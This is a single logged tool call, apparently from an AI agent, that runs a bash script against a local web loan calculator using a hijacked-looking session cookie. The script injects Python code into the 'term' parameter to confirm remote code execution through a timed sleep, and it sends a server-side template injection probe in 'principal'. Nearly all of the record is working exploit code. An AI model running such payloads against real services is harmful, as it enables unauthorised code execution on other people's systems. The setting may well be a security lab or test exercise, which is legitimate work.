# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"C='session=eyJ1c2VyX2lkIjoxfQ.aw46kw.TU9a2N1LyWBODcM_IBJdw-bqvy4'\nB='http://127.0.0.1:32932'\necho '=== baseline term=3 ==='\ncurl -s -o /dev/null -w 'code=%{http_code} time=%{time_total}\\n' \"$B/amortization?term=3\" -H \"Cookie: $C\"\necho '=== sleep(4) via term ==='\ncurl -s -o /tmp/s.txt -w 'code=%{http_code} time=%{time_total} size=%{size_download}\\n' -G \"$B/amortization\" --data-urlencode \"term=__import__('time').sleep(4)\" -H \"Cookie: $C\"\nhead -c 100 /tmp/s.txt; echo\necho '=== total_loan_payments baseline ==='\ncurl -s -w '\\ncode=%{http_code} time=%{time_total}\\n' \"$B/total_loan_payments?principal=100\u0026payment=1.5\u0026term=12\" -H \"Cookie: $C\"\necho '=== total_loan_payments principal SSTI ==='\ncurl -s -w '\\ncode=%{http_code} time=%{time_total}\\n' -G \"$B/total_loan_payments\" --data-urlencode 'principal={{7*7}}' --data-urlencode 'payment=1.5' --data-urlencode 'term=12' -H \"Cookie: $C\"","timeout":60},"identifier":"verify_sleep_rce"}
```

